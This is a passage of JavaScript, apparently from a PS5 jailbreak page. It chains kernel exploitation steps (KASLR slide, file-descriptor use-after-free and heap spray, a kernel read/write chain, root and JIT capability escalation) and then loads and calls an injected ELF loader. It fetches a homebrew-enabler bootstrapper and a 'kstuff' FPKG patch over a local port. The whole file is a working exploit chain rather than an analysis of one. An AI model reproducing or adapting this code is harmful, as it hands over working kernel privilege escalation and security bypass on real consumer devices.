  tlgLog('[ELF] relocs REL=' + rel.appliedRel + ' SYM=' + rel.appliedSym + ' other=' + rel.other + ' unresolved=' + rel.unresolved);
  if (rel.unresolved !== 0 || rel.other !== 0) throw new Error('unresolved/other relocations: ' + rel.missing.join(','));
  await writeChunked(rw, img, 0x4000);
  var chkOffs = [0, 0x2f5, 0x5f000];
  for (i = 0; i < chkOffs.length; i++) {
    var off = chkOffs[i];
    var got = await pieces(rw + off, 0x10);
    if (!bytesEqual(got, img.subarray(off, off + 0x10))) throw new Error('image readback mismatch at ' + hex64(off));
  }

  var rmm = await zkOJob({ c: [], mm: [0x1000] });
  var R = Number(BigInt(rmm.ma));
  var args = new Uint8Array(0x200);
  var kdata = BigInt.asUintN(64, 0xffffffff80ef0000n + SLIDE);
  put64le(args, 0x00, libk + 0x1ba50n);
  put64le(args, 0x08, BigInt(R + 0x100));
  put64le(args, 0x10, BigInt(R + 0x120));
  put64le(args, 0x18, KP.pipe_obj);
  put64le(args, 0x20, kdata);
  put64le(args, 0x28, BigInt(R + 0x140));
  put32le(args, 0x100, KP.pipe0);
  put32le(args, 0x104, KP.pipe1);
  put32le(args, 0x120, KP.master);
  put32le(args, 0x124, KP.victim);
  put32le(args, 0x140, 0);
  await write_mem(R, args);
  var rb = await pieces(R, 0x200);
  if (!bytesEqual(rb, args)) throw new Error('payload_args readback mismatch');
  EL = {
    rx: rx, rw: rw, size: size, fd: fd, alias: alias,
    entry: rx + parsed.entry_off, R: R, libk: libk, libc: libc, kdata: kdata,
  };
  tlgLog('[ELF] image written; entry=' + hex64(EL.entry) + ' payload_args=' + hex64(R));

  var stub = await zkOPass([{ address: rx + 0x5f000, args: [] }]);
  var stubVal = BigInt.asUintN(64, stub[0]);
  if ((stubVal & 0xffffffffn) !== 0x41414141n) throw new Error('elfldr stub returned ' + hex64(stubVal));
  tlgLog('[ELF] stub result 0x41414141 OK');
}

async function elfldrCallEntry() {
  tlgLog('[ELF] calling elfldr entry');
  var t0 = Date.now();
  var rr = await zkOPass([{ address: EL.entry, args: [EL.R] }]);
  var out = await pieces(EL.R + 0x140, 4);
  var outv = (out[0] | (out[1] << 8) | (out[2] << 16) | (out[3] << 24)) | 0;
  tlgLog('[ELF] entry returned after ' + ((Date.now() - t0) / 1000).toFixed(1) + 's; payloadout=' + outv);
  if (outv !== 0) throw new Error('elfldr entry payloadout=' + outv);
}

// ---------------------------------------------------------------------------
// Start AniketosHEN through socksrv 9021 (standalone, no PS5-Tools backend)
// ---------------------------------------------------------------------------

var LOADER = 'http://127.0.0.1:9021';
var HEN_API = 'http://127.0.0.1:5055';
var BOOTSTRAPPER = '/data/homebrew/TLG-Tile/bootstrapper.elf';

function reach(url, ms) {
  return new Promise(function (resolve) {
    var done = false;
    var timer = setTimeout(function () { if (!done) { done = true; resolve(false); } }, ms);
    fetch(url, { mode: 'no-cors', cache: 'no-store' }).then(
      function () { if (!done) { done = true; clearTimeout(timer); resolve(true); } },
      function () { if (!done) { done = true; clearTimeout(timer); resolve(false); } },
    );
  });
}
async function pollReach(url, totalMs, gapMs) {
  var end = Date.now() + totalMs;
  while (true) {
    var up = await reach(url, Math.min(1500, Math.max(300, end - Date.now())));
    if (up || Date.now() > end) return up;
    await sleep(gapMs);
  }
}

function tlgHenReady() {
  try { rotate_process = function () {}; } catch (ignore_rotate) {}
  tlgLog('[DONE] HEN ready — you may close this page.');
  tlgLog('[TIP] Reopen the TLG tile on the Home screen after reboot to run again.');
  try {
    var bar = document.getElementById('tlgBar');
    if (bar) {
      bar.style.background = '#b8f5c8';
      bar.style.color = '#062b0f';
      bar.style.fontWeight = 'bold';
      bar.style.textAlign = 'center';
      bar.textContent = 'HEN READY — kstuff + FPKG patch requested. You may close this page. Reopen the TLG tile after reboot.';
    }
    var term = document.getElementById('tlgTerm');
    if (term) {
      term.style.background = 'rgba(4, 28, 12, 0.94)';
      term.style.color = '#b8f5c8';
    }
    document.title = 'HEN READY';
  } catch (ignore_ui) {}
}

async function launchHen() {
  tlgLog('[HEN] waiting for ELF loader on TCP 9021');
  if (!(await pollReach(LOADER + '/', 20000, 500))) throw new Error('TCP 9021 listener did not come up');
  tlgLog('[HEN] loader is up; starting AniketosHEN bootstrapper');
  var bootUrl = LOADER + BOOTSTRAPPER + '?pipe=0';
  try {
    await fetch(bootUrl, { mode: 'no-cors', cache: 'no-store' });
  } catch (e0) {
    // The socksrv writes headers before loading the 46 MB file; a transport
    // reset after spawning still leaves the request delivered.
    tlgLog('[HEN] bootstrapper request transport: ' + (e0 && e0.message ? e0.message : e0));
  }
  tlgLog('[HEN] waiting for AniketosHEN API 5055');
  if (!(await pollReach(HEN_API + '/api/v1/health', 120000, 1000))) {
    throw new Error('AniketosHEN API 5055 did not come up (is ' + BOOTSTRAPPER + ' installed?)');
  }
  // Let the control channel (9048) and ShellUI settle before reporting ready.
  await sleep(3000);
  if (!(await reach(HEN_API + '/api/v1/health', 3000))) {
    throw new Error('AniketosHEN API 5055 stopped answering');
  }
  tlgLog('[KSTUFF] loading kstuff + FPKG patch');
  try {
    await fetch(LOADER + '/data/homebrew/TLG-Tile/kstuff.elf?pipe=0', { mode: 'no-cors', cache: 'no-store' });
  } catch (ek) {
    tlgLog('[KSTUFF] request transport: ' + (ek && ek.message ? ek.message : ek));
  }
  await sleep(5000);
  tlgLog('[OK] kstuff requested; FPKG patch installs shortly');
  tlgHenReady();
}

// ---------------------------------------------------------------------------
// Entry points
// ---------------------------------------------------------------------------

var TLG_RUNNING = false;

async function tlgMain() {
  if (TLG_RUNNING) return;
  TLG_RUNNING = true;
  tlgUI();
  tlgLog('[BOOT] page alive; starting chain');
  try {
    zkOM = native_context.module;
    zkOT = native_context.targets;
    zkOB = native_context.stage.backing;
    var q = Number(malloc(0x2e00));
    zkOQ = q - Number(zkOB);
    if (!(zkOQ >= 0 && zkOQ + 0x2e00 <= 0x20000)) throw new Error('page block out of stage: 0x' + zkOQ.toString(16));
    await zkOPipe();
    tlgLog('[BOOT] console block +0x' + zkOQ.toString(16) + ' pipe ' + zkORf + ',' + zkOWf);

    await doSlide();
    await fd16Setup();
    await fd16Victim();
    await fd16Free();
    await fd16Right();

    await fd18Room();
    await fd18Naptest();
    await fd18Tspray(48);
    await fd16Scan();
    await fd18Whoami();

    var free = freeNamedRows().length;
    tlgLog('[STALE] after seq64: ' + free + ' free named pages');
    var batch = 0;
    while (free < 20 && batch < 4) {
      batch++;
      tlgLog('[STALE] extra tspray batch ' + batch + ' (have ' + free + ', target 20)');
      await fd18Tspray(48);
      await fd16Scan();
      await fd18Whoami();
      free = freeNamedRows().length;
      tlgLog('[STALE] free named pages now: ' + free);
    }
    if (free < 19) throw new Error('only ' + free + ' free named pages (need 19)');
    tlgLog('[OK] base session ready: ' + free + ' free named pages');

    await kprepPrepare();
    await kprepReadchain();
    await kprepWrite();
    await kprepCaps();
    await checkRootIds();
    tlgLog('[OK] root/JIT caps verified');

    await elfldrPrepare();
    await elfldrCallEntry();
    tlgLog('[OK] elfldr entry returned payloadout=0');

    await launchHen();
  } catch (e) {
    tlgLog('[STOPPED] ' + (e && e.message ? e.message : String(e)));
    try { if (typeof logger !== 'undefined' && logger.error) logger.error((e && e.stack) || String(e)); } catch (ignore_log) {}
    TLG_RUNNING = false;
  }
}

// Entry point called by the offline hook after the ARW exploit has succeeded.
window.tlgOfflineStart = function () {
  tlgUI();
  setTimeout(function () {
    tlgMain().catch(function (e) {
      tlgLog('[STOPPED] ' + (e && e.message ? e.message : String(e)));
    });
  }, 0);
};

})();
